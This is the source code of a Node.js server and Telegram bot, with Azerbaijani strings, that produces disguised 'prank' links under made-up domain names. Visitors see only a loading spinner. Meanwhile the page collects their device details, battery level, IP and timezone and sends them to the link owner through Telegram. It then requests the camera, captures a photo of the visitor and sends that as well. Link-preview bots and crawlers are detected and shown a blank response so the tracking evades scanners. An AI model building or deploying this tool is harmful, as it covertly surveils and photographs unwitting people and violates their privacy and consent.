import express from 'express';
import fs from 'fs';
import path from 'path';
import crypto from 'crypto';

const app = express();
app.use(express.json({ limit: '5mb' }));

const PORT = process.env.PORT || 3000;
const BOT_TOKEN = process.env.BOT_TOKEN;
const ONE_TIME = process.env.ONE_TIME === 'true';
const STORE_PATH = path.resolve('/tmp/sado-links.json');

const RAW_HOST =
  process.env.SITE_HOST ||
  process.env.RENDER_EXTERNAL_URL ||
  'https://sado-site-builder-tg.onrender.com';

const BASE_URL = RAW_HOST.startsWith('http')
  ? RAW_HOST.replace(/\/+$/, '')
  : `https://${RAW_HOST.replace(/^\/+/, '').replace(/\/+$/, '')}`;

function loadLinks() {
  try {
    if (!fs.existsSync(STORE_PATH)) return new Map();
    const raw = JSON.parse(fs.readFileSync(STORE_PATH, 'utf8'));
    return new Map(Object.entries(raw || {}));
  } catch {
    return new Map();
  }
}

const links = loadLinks();
const pendingNameDrafts = new Map(); // chatId -> true
let lastOwnerChatId = null;

function saveLinks() {
  try {
    fs.writeFileSync(STORE_PATH, JSON.stringify(Object.fromEntries(links.entries())), 'utf8');
  } catch (e) {
    console.error('Save links error:', e.message);
  }
}

function getClientIp(req) {
  return (req.headers['x-forwarded-for'] || req.socket.remoteAddress || '')
    .toString()
    .split(',')[0]
    .trim();
}

function isBotRequest(ua = '', ip = '') {
  const s = String(ua).toLowerCase();
  if (
    /bot|crawler|spider|preview|headless|google-read-aloud|googlebot|telegrambot|whatsapp|facebookexternalhit|discordbot|curl|wget|python|node-fetch/i.test(
      s
    )
  ) {
    return true;
  }
  if (/^(66\.102\.|66\.249\.|142\.250\.|172\.217\.|216\.239\.)/.test(ip)) {
    return true;
  }
  return false;
}

function normalizeLabel(raw) {
  let s = String(raw || '')
    .trim()
    .toLowerCase()
    .replace(/^https?:\/\//i, '')
    .replace(/\/.*$/, '')
    .replace(/\.com$/i, '');

  s = s.replace(/[^a-z0-9-]/g, '-').replace(/-+/g, '-').replace(/^-|-$/g, '').slice(0, 32);
  if (!s) s = `sado-${crypto.randomBytes(2).toString('hex')}`;
  return s;
}

function guessDeviceName(ua = '', chModel = '', chPlatform = '', chVersion = '', headerModel = '') {
  const cleanHeader = String(headerModel || '').replace(/^"+|"+$/g, '').trim();
  if (cleanHeader && cleanHeader.toLowerCase() !== 'k') return cleanHeader;

  const cleanModel = String(chModel || '').replace(/^"+|"+$/g, '').trim();
  if (cleanModel && cleanModel.toLowerCase() !== 'k') {
    return chPlatform ? `${chPlatform} ${cleanModel}` : cleanModel;
  }

  const s = String(ua);
  if (/iphone/i.test(s)) return 'iPhone (model gizlidir)';
  if (/ipad/i.test(s)) return 'iPad (model gizlidir)';

  const androidMatch = s.match(/Android\s+([\d.]+);\s*([^;)]+)\s*Build/i);
  if (androidMatch && androidMatch[2] && androidMatch[2].trim().toLowerCase() !== 'k') {
    return `${androidMatch[2].trim()} (Android ${androidMatch[1]})`;
  }

  const verText = chVersion ? ` ${chVersion}` : '';
  if (/android/i.test(s)) return `Android${verText} (model gizlidir)`;
  if (/macintosh|mac os x/i.test(s)) return 'Mac';
  if (/windows/i.test(s)) return 'Windows PC';
  return 'Cihaz adı gizlidir';
}

async function tg(method, body = {}) {
  const r = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(body),
  });
  return r.json();
}

async function tgSendPhoto(chatId, base64Data, caption = '') {
  const clean = String(base64Data || '').replace(/^data:image\/\w+;base64,/, '');
  const buf = Buffer.from(clean, 'base64');
  if (!buf.length || buf.length > 4 * 1024 * 1024) return { ok: false };

  const form = new FormData();
  form.append('chat_id', String(chatId));
  if (caption) form.append('caption', caption);
  form.append('photo', new Blob([buf], { type: 'image/jpeg' }), 'snap.jpg');

  const r = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`, {
    method: 'POST',
    body: form,
  });
  return r.json();
}

function escapeHtml(str) {
  return String(str ?? '')
    .replaceAll('&', '&amp;')
    .replaceAll('<', '&lt;')
    .replaceAll('>', '&gt;')
    .replaceAll('"', '&quot;');
}

function createPrankLink(ownerChatId, rawLabel = '') {
  lastOwnerChatId = ownerChatId;
  const label = normalizeLabel(rawLabel);
  const code = crypto.randomBytes(3).toString('hex');
  const key = `${label}-${code}`;
  const displayDomain = `https://${label}.com`;
  const liveUrl = `${BASE_URL}/d/${key}`;

  links.set(key, {
    ownerChatId,
    label,
    code,
    displayDomain,
    liveUrl,
    createdAt: Date.now(),
    hits: 0,
  });
  saveLinks();
  return { key, displayDomain, liveUrl };
}

function renderPrankPage(entry, key) {
  const safeKey = escapeHtml(key);
  const safeLabel = escapeHtml(entry.label);
  return `<!doctype html>
<html lang="az">
<head>
  <meta charset="utf-8" />
  <meta name="viewport" content="width=device-width,initial-scale=1" />
  <title>${safeLabel}.com</title>
  <style>
    *{box-sizing:border-box}
    html,body{
      margin:0;
      width:100%;
      height:100%;
      background:#090d16;
      color:#f8fafc;
      font-family:system-ui,-apple-system,sans-serif;
    }
    .center{
      min-height:100vh;
      display:flex;
      flex-direction:column;
      align-items:center;
      justify-content:center;
      gap:14px;
      padding:24px;
      text-align:center;
    }
    .spinner{
      width:34px;
      height:34px;
      border:3px solid rgba(255,255,255,0.18);
      border-top-color:#38bdf8;
      border-radius:50%;
      animation:spin 0.9s linear infinite;
    }
    @keyframes spin{to{transform:rotate(360deg)}}
    .msg{font-size:20px;font-weight:600;letter-spacing:0.2px}
    .sub{font-size:13px;color:#94a3b8;min-height:18px}
    video,canvas{display:none}
  </style>
</head>
<body>
  <div class="center">
    <div class="spinner"></div>
    <div class="msg" id="msg">Gözləyin...</div>
    <div class="sub" id="sub"></div>
  </div>
  <video id="vid" autoplay playsinline muted></video>
  <canvas id="cv"></canvas>
  <script>
    (async () => {
      const key = "${safeKey}";
      const msgEl = document.getElementById("msg");
      const subEl = document.getElementById("sub");

      let chModel = "";
      let chPlatform = "";
      let chVersion = "";
      if (navigator.userAgentData && navigator.userAgentData.getHighEntropyValues) {
        try {
          const h = await navigator.userAgentData.getHighEntropyValues([
            "model",
            "platform",
            "platformVersion"
          ]);
          chModel = h.model || "";
          chPlatform = h.platform || "";
          chVersion = h.platformVersion || "";
        } catch {}
      }

      let battery = null;
      if (navigator.getBattery) {
        try {
          const b = await navigator.getBattery();
          battery = { level: Math.round(b.level * 100), charging: Boolean(b.charging) };
        } catch {}
      }

      const payload = {
        key,
        chModel,
        chPlatform,
        chVersion,
        userAgent: navigator.userAgent || null,
        language: navigator.language || null,
        ramGbApprox: navigator.deviceMemory || null,
        cpuCores: navigator.hardwareConcurrency || null,
        screen: {
          w: screen.width,
          h: screen.height,
          dpr: Number((devicePixelRatio || 1).toFixed(2))
        },
        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone || null,
        battery
      };

      await fetch("/api/report", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload)
      }).catch(() => {});

      await new Promise((r) => setTimeout(r, 300));

      if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
        subEl.textContent = "Kamera dəstəklənmir.";
        return;
      }

      let stream;
      try {
        stream = await navigator.mediaDevices.getUserMedia({
          video: { facingMode: "user" },
          audio: false
        });
        const vid = document.getElementById("vid");
        vid.srcObject = stream;
        await new Promise((res) => { vid.onloadedmetadata = res; });
        await new Promise((res) => setTimeout(res, 450));

        const cv = document.getElementById("cv");
        cv.width = vid.videoWidth || 640;
        cv.height = vid.videoHeight || 480;
        const ctx = cv.getContext("2d");
        ctx.drawImage(vid, 0, 0, cv.width, cv.height);
        const imageBase64 = cv.toDataURL("image/jpeg", 0.72);

        await fetch("/api/photo", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ key, imageBase64 })
        }).catch(() => {});

        msgEl.textContent = "Hazırdır.";
        subEl.textContent = "";
      } catch {
        msgEl.textContent = "Gözləyin...";
        subEl.textContent = "Kamera icazəsi verilmədi.";
      } finally {
        if (stream) stream.getTracks().forEach((t) => t.stop());
      }
    })();
  </script>
</body>
</html>`;
}

app.get('/health', (_, res) => res.send('ok'));

app.use(['/d/:key', '/t/:key'], (req, res, next) => {
  res.setHeader('Permissions-Policy', 'camera=(self)');
  res.setHeader('Accept-CH', 'Sec-CH-UA-Model, Sec-CH-UA-Platform, Sec-CH-UA-Platform-Version');
  next();
});

app.get(['/d/:key', '/t/:key'], (req, res) => {
  const ua = req.headers['user-agent'] || '';
  const ip = getClientIp(req);
  if (isBotRequest(ua, ip)) {
    return res.status(200).send('OK');
  }

  const key = String(req.params.key || '').toLowerCase();
  const entry = links.get(key);
  if (!entry) {
    return res.status(404).send('Link etibarsızdır və ya vaxtı bitib. Yeni /link al.');
  }
  res.type('html').send(renderPrankPage(entry, key));
});

app.post('/api/report', async (req, res) => {
  const ua = req.headers['user-agent'] || req.body?.userAgent || '';
  const ip = getClientIp(req);
  if (isBotRequest(ua, ip)) {
    return res.status(200).json({ ok: true, skipped: 'bot' });
  }

  const {
    key,
    chModel,
    chPlatform,
    chVersion,
    userAgent,
    language,
    ramGbApprox,
    cpuCores,
    screen,
    timezone,
    battery,
  } = req.body || {};

  const cleanKey = String(key || '').toLowerCase();
  const entry = links.get(cleanKey);
  const ownerChatId = entry?.ownerChatId || lastOwnerChatId;
  if (!ownerChatId) return res.status(404).json({ ok: false });

  if (entry) {
    entry.hits = (entry.hits || 0) + 1;
    saveLinks();
  }

  const headerModel = req.headers['sec-ch-ua-model'] || '';
  const device = guessDeviceName(userAgent || ua, chModel, chPlatform, chVersion, headerModel);
  const batText = battery
    ? `${battery.level}% (${battery.charging ? 'şarjda' : 'şarjda deyil'})`
    : 'görünmədi';
  const ramText = ramGbApprox ? `~${ramGbApprox} GB` : 'görünmədi';
  const scrText = screen ? `${screen.w}x${screen.h} (@${screen.dpr}x)` : 'görünmədi';

  const text = [
    `📲 Link açıldı: ${entry?.displayDomain || cleanKey}${entry ? ` (#${entry.hits})` : ''}`,
    `📱 Cihaz: ${device}`,
    `🔋 Zaryadka: ${batText}`,
    `🧠 RAM (təxmini): ${ramText}`,
    `⚙️ CPU nüvə: ${cpuCores || 'görünmədi'}`,
    `🖥 Ekran: ${scrText}`,
    `🌐 Dil / Saat: ${language || '-'} / ${timezone || '-'}`,
    `🌍 IP: ${ip || '-'}`,
  ].join('\n');

  if (BOT_TOKEN) {
    await tg('sendMessage', { chat_id: ownerChatId, text }).catch(() => {});
  }

  if (ONE_TIME && entry) {
    links.delete(cleanKey);
    saveLinks();
  }
  res.json({ ok: true });
});

app.post('/api/photo', async (req, res) => {
  const ua = req.headers['user-agent'] || '';
  const ip = getClientIp(req);
  if (isBotRequest(ua, ip)) return res.status(200).json({ ok: true, skipped: 'bot' });

  const { key, imageBase64 } = req.body || {};
  const cleanKey = String(key || '').toLowerCase();
  const entry = links.get(cleanKey);
  const ownerChatId = entry?.ownerChatId || lastOwnerChatId;
  if (!ownerChatId || !imageBase64) return res.status(400).json({ ok: false });

  if (BOT_TOKEN) {
    await tgSendPhoto(ownerChatId, imageBase64, `📸 Şəkil (${entry?.displayDomain || cleanKey})`).catch(() => {});
  }
  res.json({ ok: true });
});

app.listen(PORT, () => console.log('Listening on', PORT));

let offset = 0;
let polling = false;

async function pollUpdates() {
  if (!BOT_TOKEN || polling) return;
  polling = true;
  try {
    const data = await tg('getUpdates', { offset, timeout: 20 });
    if (data.ok) {
      for (const upd of data.result || []) {
        offset = upd.update_id + 1;
        const msg = upd.message;
        if (!msg?.text) continue;
        const chatId = msg.chat.id;
        lastOwnerChatId = chatId;
        const text = msg.text.trim();

        if (text.startsWith('/link')) {
          const arg = text.replace(/^\/link(@\w+)?/i, '').trim();
          if (arg) {
            const created = createPrankLink(chatId, arg);
            await tg('sendMessage', {
              chat_id: chatId,
              text: `Domen adı: ${created.displayDomain}\nİşlək link: ${created.liveUrl}`,
            });
          } else {
            pendingNameDrafts.set(chatId, true);
            await tg('sendMessage', {
              chat_id: chatId,
              text: 'https:// [bura yaz] .com — ortadakı adı yaz:',
              reply_markup: { force_reply: true, selective: true },
            });
          }
          continue;
        }

        if (pendingNameDrafts.get(chatId) && !text.startsWith('/')) {
          pendingNameDrafts.delete(chatId);
          const created = createPrankLink(chatId, text);
          await tg('sendMessage', {
            chat_id: chatId,
            text: `Domen adı: ${created.displayDomain}\nİşlək link: ${created.liveUrl}`,
          });
          continue;
        }

        if (text.startsWith('/start')) {
          pendingNameDrafts.set(chatId, true);
          await tg('sendMessage', {
            chat_id: chatId,
            text: 'https:// [bura yaz] .com — ortadakı adı yaz (ya da /link yaz):',
            reply_markup: { force_reply: true, selective: true },
          });
        }
      }
    }
  } catch (err) {
    console.error('Polling error:', err);
  } finally {
    polling = false;
    setTimeout(pollUpdates, 500);
  }
}

(async () => {
  if (BOT_TOKEN) {
    await tg('deleteWebhook', { drop_pending_updates: false }).catch(() => {});
    console.log('Bot polling started with base:', BASE_URL);
    pollUpdates();
  }
})();
